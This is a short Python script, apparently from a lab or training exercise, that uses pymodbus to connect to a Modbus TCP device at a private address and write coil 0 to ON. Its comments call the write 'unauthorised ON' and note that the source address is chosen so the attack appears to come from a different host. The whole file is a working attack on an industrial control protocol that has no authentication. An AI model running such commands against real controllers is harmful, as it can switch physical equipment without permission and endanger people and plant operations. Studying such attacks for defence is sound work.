from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient(
    "10.149.245.204",
    port=502,
    source_address=("10.149.245.250", 0),   # attack comes from .250, not .179, the 0 means pick any free port.
)
client.connect()

result = client.write_coil(0, True)   # unauthorised ON
print("error?", result.isError())

client.close()